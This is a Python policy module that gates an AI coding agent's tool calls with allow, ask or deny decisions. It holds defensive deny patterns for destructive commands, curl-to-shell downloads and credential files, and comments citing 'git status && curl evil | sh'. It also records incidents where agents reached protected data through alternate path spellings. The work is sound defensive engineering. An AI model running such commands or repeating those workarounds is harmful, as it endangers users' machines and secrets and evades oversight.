"""Tool-call policy: every tool call an actor makes is decided here (allow / ask / deny).

Order of evaluation (first match wins):
  1. hard denies — paths and commands that are never allowed, whatever the config says (also: writing files
     through the shell, and waiting in a sleep loop that no `timeout` bounds; both deny with guidance)
  2. path containment — only the ticket workspace (+ read-only dirs) is reachable
  3. taint — a session that read untrusted content must ask before acting externally
  4. the project's permission mode (like Claude Code's modes, Codex's approval presets, Kiro's tool trust):
     - read_only: reads and read-only commands run; every change asks
     - workspace (default): reads, edits and commands that only change the ticket's workspace run; the network,
       other folders and unknown programs ask
     - folder: everything whose paths stay in the workspace runs, any program included (no OS sandbox: a script
       is trusted to keep to its folder); the network and other folders ask
     - full: everything runs except the hard denies and team policies
  5. "always allow" rules (per project, by command prefix) and the position's allow-list
  6. default: ask
"""

from __future__ import annotations

import fnmatch
import os
import re
from dataclasses import dataclass, field
from enum import StrEnum
from pathlib import Path
from typing import Any

from mimions.domain.org import Position, Rule
from mimions.domain.team import mcp_unattended
from mimions.security import shell


class Decision(StrEnum):
    ALLOW = "allow"
    ASK = "ask"
    DENY = "deny"


class Risk(StrEnum):
    READ = "read"
    WRITE_LOCAL = "write_local"
    EXEC = "exec"
    EXTERNAL = "external"
    DESTRUCTIVE = "destructive"


@dataclass(frozen=True)
class Verdict:
    decision: Decision
    risk: Risk
    reason: str = ""
    taints: bool = False  # the result of this call is untrusted content
    suggestions: list[dict[str, str]] | None = None  # what an approval card offers to remember (None: derive it)


@dataclass
class ToolCallContext:
    position: Position
    workspace: Path | None
    tainted: bool = False
    extra_read_dirs: list[Path] = field(default_factory=list)
    allow_rules: list[str] = field(default_factory=list)  # "always allow" rules (project's, then actor's)
    trust_all: bool = False  # actor in "allow everything" mode
    mode: str = "workspace"  # the project's permission mode: read_only | workspace | folder | full
    project_commands: list[str] = field(default_factory=list)  # the project's own test/build/lint commands
    # The team's outside MCP servers of this run: server → globs of its bare tool names that run without asking
    mcp_allowed: dict[str, list[str]] = field(default_factory=dict)
    # runs/<run_id> folders of this ticket's runs: their check-*.txt logs may be read (AO-42)
    check_log_dirs: list[Path] = field(default_factory=list)


MODES =("read_only", "workspace", "folder", "full")
MODE_LIMIT = {"read_only": shell.Kind.READ, "workspace": shell.Kind.WORKSPACE, "folder": shell.Kind.LOCAL}
GIT_PUSH = re.compile(r"(?:^|[;&|(\s])git(?:\s+-[cC]\s+\S+)*\s+push\b")
GIT_PUSH_REASON = (
    "Do not push. The office pushes the branch itself: call pr_create when a code host is connected; when none is, "
    "the branch is reviewed and merged on this machine, so write the pr-description and call stage_complete."
)
# AO-13, AO-48, AO-49, AO-50, AO-71, AO-76 kept trying office.db for run figures: say it is blocked on purpose
OFFICE_DATA_HINT = (
    "This is the office's own data (its database, config, secrets), blocked on purpose for every ticket. "
    "Run figures: run_events (self-improvement tickets only). Anything else: ask_human."
)
GIT_WORKTREE_ADD = re.compile(r"(?:^|[;&|(\s])git(?:\s+-[cC]\s+\S+)*\s+worktree\s+add\b")
GIT_WORKTREE_ADD_REASON = (
    "Do not build a worktree (git worktree add): the office cannot remove it for you and it stays in your working "
    "directory. To know whether a test is red on main too, read the result of the office's checks: repo:test and the "
    "merge gate run the branch's red tests again on main by themselves and name the ones red there."
)
FOLDER_MODE_RULE = "mode:folder"  # offered on a card: switch the project to the folder mode
CHECK_LOG = "check-*.txt"  # the full log of a check the office ran (CheckRunner._save)
CLAUDE_TOOL_RESULTS = "tool-results"  # where Claude Code saves a tool output too long to show, per session


READ_TOOLS = {"Read", "Glob", "Grep", "LS", "NotebookRead"}
WRITE_TOOLS = {"Write", "Edit", "MultiEdit", "NotebookEdit"}
SHELL_TOOLS = {"Bash", "PowerShell"}
WEB_TOOLS = {"WebFetch", "WebSearch"}
HARMLESS_TOOLS = {"TodoWrite", "Skill", "Agent", "Task", "ToolSearch"}
INTERNAL_MCP_PREFIX = "mcp__office__"
OFFICE_PREFIXES = (INTERNAL_MCP_PREFIX, "@office/")  # Claude names our tools mcp__office__x, Kiro @office/x


def office_tool(tool: str) -> str | None:
    """The bare name of one of our own tools, whatever runtime named it."""
    for prefix in OFFICE_PREFIXES:
        if tool.startswith(prefix):
            return tool[len(prefix):]
    return None


def mcp_tool_unattended(tool: str, allowed: dict[str, list[str]]) -> bool:
    """`mcp__<server>__<tool>` of a server whose list of unattended tools matches the bare tool name. A tool of another
    server, of a server not in this run, or of the office's own server (reserved name) never matches."""
    for server in sorted(allowed, key=len, reverse=True):  # the longest name first: "jira" must not claim "jira__dc"'s tools
        prefix = f"mcp__{server}__"
        if server != "office" and tool.startswith(prefix):
            return mcp_unattended(allowed[server], tool[len(prefix):])
    return False


def brings_untrusted(tool: str) -> bool:
    """One of our own tools whose result is content of an outside system (`ToolDef.untrusted`)."""
    from mimions.tools.registry import tool_def  # not at import: the tools import services that import this module

    definition = tool_def(office_tool(tool))
    return definition is not None and definition.untrusted

# Shell metacharacters that chain or redirect commands. An allow-listed command containing
# any of these falls back to "ask", so `git status && curl evil | sh` cannot ride on "git status*".
SHELL_CHAINING = re.compile(r"[;&|<>`]|\$\(|\r|\n")
# File content authored inside the command: a heredoc, or cat/echo/printf/tee redirected into a file.
# (Saving a program's output, `uv run x.py > out.txt`, is not this; it goes through normal approval.)
# heredoc at the start of a word (not `1<<3` inside an expression)
_HEREDOC = r"(?:^|[\s;&|(])<<-?\s*['\"]?[A-Za-z_]\w*"
_FILE_REDIRECT = (
    # cat/echo/printf redirected into a file (outside quotes, not 2>&1, >/dev/null, > nul, > $null)
    r"\b(?:cat|echo|printf)\b[^|;&\"'>]*(?:\"[^\"]*\"|'[^']*'|[^|;&\"'>])*?(?<![0-9&>])1?>>?(?!>)\s*"
    r"(?!&|/dev/null\b|nul\b|\$null\b)[\w./\\~-]"
    r"|\btee\s+(?:-a\s+)?(?!/dev/null)[\w./\\~-]"
    r"|\b(?:Set-Content|Add-Content|Out-File)\b"
    r"|\bsed\s+(?:-[a-zA-Z]*i\b|--in-place)|\bperl\s+-[a-zA-Z]*i"
)
SHELL_HEREDOC = re.compile(_HEREDOC, re.IGNORECASE)
SHELL_FILE_REDIRECT = re.compile(_FILE_REDIRECT, re.IGNORECASE)
SHELL_FILE_WRITE = re.compile(f"{_HEREDOC}|{_FILE_REDIRECT}", re.IGNORECASE)


def writes_file(command: str, dialect: str = "sh") -> bool:
    """The command authors file content (SHELL_FILE_WRITE). In sh a `<<` that is only text (quoted or escaped,
    shell.specials_are_text) is no heredoc; PowerShell is judged on the whole text."""
    if SHELL_FILE_REDIRECT.search(command):
        return True
    return bool(SHELL_HEREDOC.search(command)) and (dialect != "sh" or shell.specials_are_text(command) is not True)

WAIT_LOOP_REASON = (
    "Do not run a command in the background and wait for it with a sleep loop (until/while … sleep): it waits forever "
    "if the command dies. Run long commands (tests, builds) in the foreground, one command per call. If you really "
    "must wait, wrap the loop in `timeout N` (timeout 300 bash -c '…')."
)

WHOLE_SUITE_REASON = (
    "Do not run the whole test suite (pytest without a test file or -k): it takes about 10 minutes and holds a run "
    "slot. Call test_related, or run the test files of what you changed (pytest tests/test_x.py, -k expr). The "
    "office runs the whole suite at stage_complete when the ticket's test_scope is \"all\"; ask a person to set it "
    "if the whole suite must run. A test already red on main: write down its name and the main commit, do not run "
    "the suite to prove it."
)
_PYTHONS = {"python", "python3", "py"}
_PYTESTS = {"pytest", "py.test"}


def _pytest_args(argv: list[str]) -> list[str] | None:
    """The arguments given to pytest when the command runs it (`pytest`, `py -m pytest`, `uv run [python -m] pytest`),
    else None."""
    if argv[:2] and shell.program_name(argv[0]) == "uv" and argv[1] == "run":
        argv = argv[2:]
        while argv and argv[0].startswith("-"):  # uv run --frozen …
            argv = argv[1:]
    if argv and shell.program_name(argv[0]) in _PYTHONS:
        argv = argv[1:]
        while argv and argv[0].startswith("-") and argv[0] != "-m":  # py -3 -m pytest
            argv = argv[1:]
        if argv[:2] != ["-m", "pytest"]:
            return None
        return argv[2:]
    if argv and shell.program_name(argv[0]) in _PYTESTS:
        return argv[1:]
    return None


def whole_suite(command: str, dialect: str = "sh") -> bool:
    """True when a command of the line runs pytest without a test path and without -k. A test path is a `.py` file,
    a `::` node or a sub-folder (`tests/unit`); a top folder alone (`tests/`, `./`) is the whole suite."""
    if "test" not in command.lower():
        return False
    parts = shell.split(command, dialect)
    for part in parts or []:
        args = _pytest_args(shell.unwrap(part).argv)
        if args is None or any(arg.startswith("-k") for arg in args):
            continue
        paths = [arg.rstrip("/\\") for arg in args if not arg.startswith("-")]
        if not any(re.search(r"\w[/\\]\w|::|\.py$", arg) for arg in paths):
            return True
    return False

HARD_DENY_REASON = "command matches a hard safety rule"
# Matched on the whole line.
HARD_DENY_COMMANDS = {
    name: re.compile(pattern, re.IGNORECASE)
    for name, pattern in (
        ("rm -r /", r"\brm\s+-[a-z]*r[a-z]*\s+(/|~|\*|[a-z]:[\\/]?\s*$)"),
        ("del /s", r"\bdel\s+/[sq]"),
        ("format", r"\bformat(\.com)?\s+[a-z]:"),
        ("Remove-Item -Recurse", r"\bRemove-Item\b.*-Recurse.*\b[a-z]:\\\s*$"),
        (
            "download piped to a shell",
            r"(curl|wget|iwr|Invoke-WebRequest|irm|Invoke-RestMethod)\b[^|]*\|\s*(sh|bash|iex|Invoke-Expression|py|python)\b",
        ),
        ("git push --force", r"\bgit\s+push\b.*(--force|-f\b)"),
        ("secret file", r"\.credentials\.json|id_rsa|id_ed25519|\.ssh[\\/]|\.aws[\\/]credentials|\.git-credentials"),
    )
}
# Programs that harm the machine: matched on the words of each command, except the arguments of a program that only
# reads them as data (AO-86: `ls tests | grep -iE "restart|shutdown"` was denied).
HARD_DENY_PROGRAMS = {
    name: re.compile(pattern, re.IGNORECASE)
    for name, pattern in (
        ("reg add/delete", r"\breg(\.exe)?\s+(add|delete)\b"),
        ("Set-MpPreference", r"\bSet-MpPreference\b"),
        ("shutdown", r"\b(shutdown|Stop-Computer|Restart-Computer)\b"),
        ("cipher /w", r"\bcipher\s+/w"),
        ("vssadmin/bcdedit/diskpart", r"\bvssadmin\b|\bbcdedit\b|\bdiskpart\b"),
    )
}
_DATA_PROGRAMS = shell.GREP_LIKE | {"ls", "dir", "cat", "head", "tail", "wc", "echo", "findstr", "select-string", "sls"}
# A word naming one of these may run text as a command (`echo shutdown | sh`, `rg --pre shutdown`): judge the whole line.
_RUNS_TEXT = {
    "sh", "bash", "zsh", "dash", "ksh", "fish", "cmd", "powershell", "pwsh", "wsl", "iex", "invoke-expression",
    "eval", "xargs", "py", "python", "python3", "node", "perl", "ruby", "start-process",
}
# Same, only as the program: `.` is mostly a path (`grep -rn shutdown .`), `echo shutdown | . /dev/stdin` runs it.
_RUNS_TEXT_AS_PROGRAM = {"source", ".", "at", "batch", "exec"}


def hard_deny_rule(command: str, dialect: str = "sh") -> str | None:
    """The name of the hard safety rule the command matches, or None."""
    for name, pattern in HARD_DENY_COMMANDS.items():
        if pattern.search(command):
            return name
    texts = _program_texts(command, dialect)
    for name, pattern in HARD_DENY_PROGRAMS.items():
        if any(pattern.search(text) for text in texts):
            return name
    return None


def _program_texts(command: str, dialect: str) -> list[str]:
    """What the program rules are matched on: each command without data arguments, or the whole line when it cannot
    be split or may run text as a command."""
    parts = shell.split(command, dialect)
    if parts is None or any(_runs_text(part) for part in parts):
        return [command]
    return [" ".join(_program_words(shell.unwrap(part).argv)) for part in parts]


def _runs_text(part: shell.Command) -> bool:
    argv = shell.unwrap(part).argv
    if argv and shell.program_name(argv[0]) in _RUNS_TEXT_AS_PROGRAM:
        return True
    return any(shell.program_name(word) in _RUNS_TEXT or word.startswith("--pre") for word in part.argv)


def _program_words(argv: list[str]) -> list[str]:
    """The words of a command a program rule looks at: only the program when it reads its arguments as data."""
    if argv and shell.program_name(argv[0]) in _DATA_PROGRAMS:
        return argv[:1]
    return argv


def _home_sensitive() -> list[Path]:
    home = Path.home()
    paths = [home / ".ssh", home / ".claude", home / ".aws", home / ".config" / "gh", home / ".git-credentials", home / ".kiro"]
    appdata = os.environ.get("APPDATA")
    localappdata = os.environ.get("LOCALAPPDATA")
    if appdata:
        paths += [Path(appdata) / "Microsoft" / "Credentials", Path(appdata) / "Microsoft" / "Protect"]
    if localappdata:
        paths += [Path(localappdata) / "Google" / "Chrome" / "User Data", Path(localappdata) / "Microsoft" / "Edge" / "User Data"]
    return paths


def _claude_project_dir(workspace: Path) -> str:
    """The folder Claude Code keeps a workspace's sessions in: every character but a letter or digit becomes '-'."""
    return re.sub(r"[^A-Za-z0-9]", "-", str(workspace))


def _protected_forms(prot: Path) -> list[str]:
    """The ways a shell command can spell a protected location, lowercase with forward slashes."""
    # AO-49 read office.db through `py -c "sqlite3.connect('C:/Users/.../office.db')"`: on Windows str(prot) has
    # backslashes, so a command written with /, /c/ (Git Bash) or ~ slipped past a plain substring match.
    posix = prot.as_posix().lower()
    forms = [posix]
    if prot.drive.endswith(":"):
        forms.append("/" + prot.drive[0].lower() + posix[len(prot.drive):])
    try:
        relative = prot.relative_to(Path.home().resolve()).as_posix().lower()
    except ValueError:
        return forms
    forms += [f"{home}/{relative}" for home in ("~", "$home", "${home}", "%userprofile%", "$env:userprofile")]
    return forms


class PolicyEngine:
    def __init__(self, *, protected_dirs: list[Path] | None = None) -> None:
        # protected_dirs: our own data dir (db, config, secrets) — never reachable by actors.
        self.office_dirs = [p.resolve() for p in protected_dirs or []]
        self.protected = [*(p.resolve() for p in _home_sensitive()), *self.office_dirs]
        self._protected_spellings = [form for prot in self.protected for form in _protected_forms(prot)]
        self._office_spellings = [form for prot in self.office_dirs for form in _protected_forms(prot)]
        self._claude_projects = (Path.home() / ".claude" / "projects").resolve()

    def decide(self, tool: str, args: dict[str, Any], ctx: ToolCallContext, *, external: bool = False) -> Verdict:
        """external: one of our own tools that acts outside the machine (Jira comment, pull request…)."""
        verdict = self._ticket_external(tool, ctx) if external else self._decide(tool, args, ctx)
        if verdict.decision != Decision.ASK:
            return verdict  # hard denies, protected paths and position denies are never overridden
        target = target_of(tool, args)
        for rule in ctx.allow_rules:
            if tool in SHELL_TOOLS and SHELL_CHAINING.search(target):
                break  # a chain is matched command by command (_chain): `git status*` must not cover `git status && curl …`
            if rule_matches(rule, tool, target):
                return Verdict(Decision.ALLOW, verdict.risk, f"allowed by rule {rule}", verdict.taints)
        if ctx.trust_all or ctx.mode == "full":
            return Verdict(Decision.ALLOW, verdict.risk, "allowed: full trust", verdict.taints)
        return verdict

    def _decide(self, tool: str, args: dict[str, Any], ctx: ToolCallContext) -> Verdict:
        if tool in HARMLESS_TOOLS:
            return Verdict(Decision.ALLOW, Risk.READ)
        if office_tool(tool) is not None:
            # Our own tools enforce their own rules (ticket ownership, ask_user, …). The ones that bring in a document
            # of an outside system taint the session: what it says is data, and acting outside afterwards asks first.
            return Verdict(Decision.ALLOW, Risk.READ, taints=brings_untrusted(tool))
        if tool in READ_TOOLS:
            return self._file_access(tool, args, ctx, write=False)
        if tool in WRITE_TOOLS:
            return self._file_access(tool, args, ctx, write=True)
        if tool in SHELL_TOOLS:
            return self._shell(str(args.get("command", "")), ctx, "ps" if tool == "PowerShell" else "sh")
        if tool in WEB_TOOLS:
            rule = ctx.position.policy.web
            return Verdict(_decision(rule), Risk.READ, f"web access is '{rule}' for this position", taints=True)
        if tool.startswith("mcp__"):
            # A team's outside MCP servers: anything that acts outside the machine.
            verdict = self._external(tool, ctx)
            if verdict.decision != Decision.DENY and mcp_tool_unattended(tool, ctx.mcp_allowed):
                # A person listed this tool of this server as one that runs without asking (a read). What it returns
                # is content of an outside system: the session is tainted, acting outside afterwards asks first.
                return Verdict(Decision.ALLOW, Risk.EXTERNAL, "tool is on the server's unattended list", taints=True)
            return verdict
        return Verdict(Decision.ASK, Risk.EXEC, f"unknown tool {tool}")

    # ---- files ----------------------------------------------------------------------------

    def _file_access(self, tool: str, args: dict[str, Any], ctx: ToolCallContext, *, write: bool) -> Verdict:
        risk = Risk.WRITE_LOCAL if write else Risk.READ
        raw = args.get("file_path") or args.get("notebook_path") or args.get("path")
        if not raw:
            # Glob/Grep without a path search the cwd, which is the workspace.
            return Verdict(Decision.ALLOW if ctx.workspace else Decision.ASK, risk)
        target = self._resolve(str(raw), ctx.workspace)
        if not write and self._own_tool_result(target, ctx.workspace):
            # Claude Code saves a long tool output there and tells the AI to Read it; ~/.claude stays protected (AO-75).
            return Verdict(Decision.ALLOW, risk)
        if self._is_protected(target):
            return Verdict(Decision.DENY, risk, _with_hint(f"{raw} is a protected location", self.is_office_data(target)))
        if ctx.workspace and _within(target, ctx.workspace):
            if write and ctx.mode == "read_only":
                return Verdict(Decision.ASK, risk, "the project is in read-only mode: changes need approval")
            return Verdict(Decision.ALLOW, risk)
        if not write and any(_within(target, d) for d in self._read_dirs(ctx)):
            return Verdict(Decision.ALLOW, risk)
        if not write and _is_check_log(target, ctx.check_log_dirs):
            return Verdict(Decision.ALLOW, risk)
        if write and any(_within(target, d) for d in self._read_dirs(ctx)):
            return Verdict(
                Decision.DENY, risk,
                f"{raw} is in a read-only folder. If the work must change the project's files, call "
                "project_access_request (the user decides with one click); do not write the files somewhere else instead.",
            )
        return Verdict(Decision.DENY, risk, f"{raw} is outside this ticket's workspace")

    def _read_dirs(self, ctx: ToolCallContext) -> list[Path]:
        dirs = [Path(d).resolve() for d in ctx.position.policy.read_only_dirs]
        return dirs + [d.resolve() for d in ctx.extra_read_dirs]

    def _is_protected(self, target: Path) -> bool:
        return any(_within(target, p) for p in self.protected)

    def is_office_data(self, target: Path) -> bool:
        """Whether a resolved path lies in the office's own data dir (its database, config, secrets)."""
        return any(_within(target, p) for p in self.office_dirs)

    def _own_tool_result(self, target: Path, workspace: Path | None) -> bool:
        """`target` (resolved) is under ~/.claude/projects/<this workspace>/<session>/tool-results/."""
        if workspace is None:
            return False
        try:
            parts = target.relative_to(self._claude_projects / _claude_project_dir(workspace)).parts
        except ValueError:
            return False
        return len(parts) >= 2 and parts[1] == CLAUDE_TOOL_RESULTS

    @staticmethod
    def _resolve(raw: str, workspace: Path | None) -> Path:
        p = Path(os.path.expandvars(os.path.expanduser(raw)))
        if not p.is_absolute() and workspace:
            p = workspace / p
        return p.resolve()

    # ---- shell ----------------------------------------------------------------------------

    def _shell(self, command: str, ctx: ToolCallContext, dialect: str = "sh") -> Verdict:
        cmd = command.strip()
        rule = hard_deny_rule(cmd, dialect)
        if rule is not None:
            return Verdict(Decision.DENY, Risk.DESTRUCTIVE, f"{HARD_DENY_REASON}: {rule}")
        # `C:\\Users\\…` (escaped in a Python string) and `C://Users//…` open the same file: collapse repeated slashes
        normalized = re.sub(r"/+", "/", cmd.replace("\\", "/")).lower()
        if any(form in normalized for form in self._protected_spellings):
            office = any(form in normalized for form in self._office_spellings)
            return Verdict(Decision.DENY, Risk.DESTRUCTIVE, _with_hint("command touches a protected location", office))
        if GIT_PUSH.search(cmd):
            # AO-23 pushed its branch to GitHub by itself at stage pr: the office pushes (pr_create, merge), never the AI
            return Verdict(Decision.DENY, Risk.EXTERNAL, GIT_PUSH_REASON)
        if ctx.workspace is not None and GIT_WORKTREE_ADD.search(cmd):
            # AO-50, AO-56, AO-59 built worktrees in .ao-tmp to look at main, then could not remove them (AO-61)
            return Verdict(Decision.DENY, Risk.WRITE_LOCAL, GIT_WORKTREE_ADD_REASON)
        policy = ctx.position.policy
        if any(fnmatch.fnmatchcase(cmd, pat) for pat in policy.bash_deny):
            return Verdict(Decision.DENY, Risk.EXEC, "command is denied for this position")
        if writes_file(cmd, dialect):
            # Writing files through the shell skips the workspace checks of Write/Edit and needs a human click
            # every time; steer the actor to the right tool instead of asking the user.
            return Verdict(
                Decision.DENY,
                Risk.WRITE_LOCAL,
                "Do not write files through the shell (heredoc or > redirection). Use the Write tool to create a file "
                "and Edit to change one, then run each command on its own (no && chains).",
            )
        if shell.wait_loop(cmd, dialect=dialect):
            # A loop that sleeps until something happens can wait forever when that never comes (SI-6). A deny,
            # not an ask: the reason reaches the actor, and no mode or rule can let it through.
            return Verdict(Decision.DENY, Risk.EXEC, WAIT_LOOP_REASON)
        if ctx.workspace is not None and whole_suite(cmd, dialect):
            # AO-49 ran `uv run pytest -q` (about 10 minutes) at stage close and held a restart and AO-57 waiting
            return Verdict(Decision.DENY, Risk.EXEC, WHOLE_SUITE_REASON)
        if ctx.workspace is not None and not cmd.lower().startswith(("powershell", "pwsh")):
            judged = self._chain(cmd, ctx, dialect)
            if judged is not None:
                return judged
        chained = bool(SHELL_CHAINING.search(cmd))
        if not chained and any(fnmatch.fnmatchcase(cmd, pat) for pat in policy.bash_allow):
            return Verdict(Decision.ALLOW, Risk.EXEC)
        parts = chain_parts(cmd)
        if parts and all(any(fnmatch.fnmatchcase(part, pat) for pat in policy.bash_allow) for part in parts):
            # `git add -A && git commit -m x`, `pytest -q 2>&1 | tail -5`: every piece is allowed on its own.
            return Verdict(Decision.ALLOW, Risk.EXEC)
        reason = "chained/redirected shell command needs approval" if chained else "shell command needs approval"
        return Verdict(_decision(policy.exec_default, allow_means_ask=chained), Risk.EXEC, reason)

    def _chain(self, cmd: str, ctx: ToolCallContext, dialect: str = "sh") -> Verdict | None:
        """Judge each command of a chain on its own (None: the line could not be split)."""
        parts = shell.split(cmd, dialect)
        if parts is None:
            return None
        tmp = shell.tmp_dir(cmd, parts, ctx.workspace, dialect)
        place = shell.Place(ctx.workspace, self._read_dirs(ctx), self.protected, tmp=tmp, dialect=dialect)
        limit = MODE_LIMIT.get(ctx.mode, shell.Kind.WORKSPACE)
        allow_list = [] if ctx.mode == "read_only" else ctx.position.policy.bash_allow
        cwd: Path | None = None
        blocking: list[tuple[shell.Command, str, shell.Kind]] = []
        worst = shell.Kind.READ
        for part in parts:
            hit = shell.touches_protected(part, place, cwd)
            if hit:
                target = shell.resolve(hit, place, cwd)
                reason = _with_hint(f"{hit} is a protected location", target is not None and self.is_office_data(target))
                return Verdict(Decision.DENY, Risk.DESTRUCTIVE, reason)
        for part in parts:
            text = shell.unwrap(part).text or part.text
            if any(rule_matches(rule, "Bash", text) for rule in ctx.allow_rules):
                continue
            kind, why = shell.classify(part, place, cwd)
            if kind != shell.Kind.READ and limit != shell.Kind.READ and (
                text in ctx.project_commands or any(fnmatch.fnmatchcase(text, pat) for pat in allow_list)
            ):
                # the project's own commands and the position's allow-list run, if their redirects stay inside
                redirects, _ = shell.classify(shell.Command(["true"], part.redirects), place, cwd)
                if redirects != shell.Kind.UNKNOWN:
                    continue
            if shell.program_name(part.argv[0]) == "cd" and kind == shell.Kind.READ:
                cwd = shell.resolve(part.argv[1] if len(part.argv) > 1 else "~", place, cwd) or cwd
            worst = shell.worst([worst, kind])
            if shell.ORDER[kind] > shell.ORDER[limit]:
                blocking.append((part, why, kind))
        if not blocking:
            return Verdict(Decision.ALLOW, Risk.READ if worst == shell.Kind.READ else Risk.WRITE_LOCAL)
        part, why = blocking[0][0], blocking[0][1]
        risk = Risk.EXTERNAL if worst == shell.Kind.NETWORK else Risk.EXEC
        reason = f"`{part.text[:120]}`: {why or 'program not known to be safe'}"
        if ctx.mode == "read_only" and worst == shell.Kind.WORKSPACE:
            reason = f"`{part.text[:120]}` changes files (read-only mode)"
        suggestions = chain_suggestions(cmd, [p for p, _, _ in blocking])
        if ctx.mode == "workspace" and all(k == shell.Kind.LOCAL for _, _, k in blocking):
            # everything that asked stays in the folder: one click can allow all of that for the project
            suggestions = [{"scope": "mode", "rule": FOLDER_MODE_RULE}, *suggestions][:4]
        return Verdict(Decision.ASK, risk, reason, suggestions=suggestions)

    # ---- external ------------------------------------------------------------------------

    def _ticket_external(self, tool: str, ctx: ToolCallContext) -> Verdict:
        """Our own tools that act outside the machine, on this ticket only (its pull request, its Jira issue).
        The plan a person approved covers them; read-only mode and a tainted session still ask."""
        if ctx.mode != "read_only" and not ctx.tainted:
            return Verdict(Decision.ALLOW, Risk.EXTERNAL, "acts on this ticket only")
        return self._external(tool, ctx)

    def _external(self, tool: str, ctx: ToolCallContext) -> Verdict:
        rule = ctx.position.policy.external
        if ctx.tainted and rule == "allow":
            return Verdict(Decision.ASK, Risk.EXTERNAL, "session read untrusted content; external actions need approval")
        return Verdict(_decision(rule), Risk.EXTERNAL, f"external tool {tool}")


CHAIN_SPLIT = re.compile(r"\s*(?:&&|\|\||;|\|)\s*")
UNSAFE_IN_CHAIN = re.compile(r"`|\$\(|\r|\n|<|(?<![0-9])>(?!&)|[0-9]>(?!&1)")


def chain_parts(cmd: str) -> list[str] | None:
    """The commands of a simple chain (&&, ||, ;, |), or None when it uses substitution or redirects into files.
    `2>&1` is fine. Quotes are not parsed: a chain character inside quotes just makes a part not match."""
    if UNSAFE_IN_CHAIN.search(cmd):
        return None
    parts = [re.sub(r"\s*2>&1\s*", " ", part).strip() for part in CHAIN_SPLIT.split(cmd)]
    return [part for part in parts if part] or None


RULE = re.compile(r"^(?P<tool>[\w*.\-]+)(?:\((?P<pattern>.*)\))?$", re.DOTALL)


def target_of(tool: str, args: dict[str, Any]) -> str:
    for key in ("command", "file_path", "notebook_path", "path", "url", "pattern", "query"):
        if key in args:
            return str(args[key])
    return ""


def rule_matches(rule: str, tool: str, target: str) -> bool:
    """Claude Code style: 'Bash' (any call), 'Bash(npm install *)' (glob on the command / path / URL)."""
    m = RULE.match(rule.strip())
    if not m or not fnmatch.fnmatchcase(tool, m.group("tool")):
        return False
    pattern = m.group("pattern")
    return pattern is None or fnmatch.fnmatchcase(target.strip(), pattern.strip())


def suggest_rules(tool: str, target: str) -> list[dict[str, str]]:
    """What an approval card offers to remember, from narrow to broad. A shell is never offered whole: "allow every
    command" is a mode (full trust), not a click on a card."""
    target = target.strip()
    options: list[dict[str, str]] = []
    if tool in SHELL_TOOLS:
        prefix = command_prefix(target.split()) if not SHELL_CHAINING.search(target) else None
        if prefix:
            options.append({"scope": "prefix", "rule": f"{tool}({prefix}*)"})
        if target and len(target) <= 300 and f"{tool}({target})" not in [o["rule"] for o in options]:
            options.append({"scope": "exact", "rule": f"{tool}({target})"})
        return options
    if target and len(target) <= 300 and target != tool:
        options.append({"scope": "exact", "rule": f"{tool}({target})"})
    options.append({"scope": "tool", "rule": tool})
    return options


LAUNCHERS = {
    # program: how many words name what it runs ("py -m ruff", "uv run pytest", "npx prettier", "node build.js")
    "py": 3, "python": 3, "python3": 3, "uv": 3, "uvx": 2, "npx": 2, "pnpx": 2, "bunx": 2, "pipx": 3,
    "node": 2, "deno": 3, "bun": 2, "bash": 2, "sh": 2, "pwsh": 3, "powershell": 3, "java": 3, "go": 2,
    "dotnet": 2, "cargo": 2, "npm": 3, "pnpm": 3, "yarn": 2, "mvn": 2, "gradle": 2,
}


def command_prefix(argv: list[str]) -> str | None:
    """What "always allow" remembers: `uvx ruff check src` → `uvx ruff`, `py -m ruff check` → `py -m ruff`,
    `kiro-cli whoami` → `kiro-cli whoami`. Never a bare interpreter (`py*` would allow any program)."""
    if not argv:
        return None
    program = shell.program_name(argv[0])
    if program in LAUNCHERS:
        words = argv[: LAUNCHERS[program]]
        if program in ("py", "python", "python3") and len(argv) > 1 and argv[1] != "-m":
            words = argv[:2]  # py script.py
        if program in ("npm", "pnpm", "yarn", "uv") and argv[1:2] != ["run"]:
            words = argv[:2]  # npm install, uv sync; npm run build keeps the script name
        if len(words) < 2 or any(len(w) > 60 for w in words):
            return None
        return " ".join(words)
    words = [argv[0]]
    if len(argv) > 1 and re.fullmatch(r"[a-z][\w:-]*", argv[1]) and "." not in argv[1]:
        words.append(argv[1])  # a subcommand, not a file or a flag
    return " ".join(words)


def chain_suggestions(cmd: str, blocking: list[Any]) -> list[dict[str, str]]:
    """For a chain, offer to remember the commands that needed the click (each matches on its own)."""
    rules: list[dict[str, str]] = []
    for part in blocking:
        prefix = command_prefix(shell.unwrap(part).argv or part.argv)
        rule = f"Bash({prefix}*)" if prefix else None
        if rule and rule not in [r["rule"] for r in rules]:
            rules.append({"scope": "prefix", "rule": rule})
    if len(blocking) == 1 and len(blocking[0].text) <= 300 and len(cmd) > len(blocking[0].text):
        pass  # the chain itself is not worth remembering
    elif cmd and len(cmd) <= 300 and not SHELL_CHAINING.search(cmd):
        rules.append({"scope": "exact", "rule": f"Bash({cmd})"})
    return rules[:4]


def _decision(rule: Rule, *, allow_means_ask: bool = False) -> Decision:
    if rule == "allow":
        return Decision.ASK if allow_means_ask else Decision.ALLOW
    return Decision.DENY if rule == "deny" else Decision.ASK


def _is_check_log(target: Path, run_dirs: list[Path]) -> bool:
    """`target` (resolved) is the log of a check right in one of the run folders, not in a subfolder of it."""
    return fnmatch.fnmatchcase(target.name, CHECK_LOG) and any(target.parent == d.resolve() for d in run_dirs)


def _with_hint(reason: str, office_data: bool) -> str:
    return f"{reason}. {OFFICE_DATA_HINT}" if office_data else reason


def _within(target: Path, root: Path) -> bool:
    try:
        target.relative_to(root)
        return True
    except ValueError:
        return False
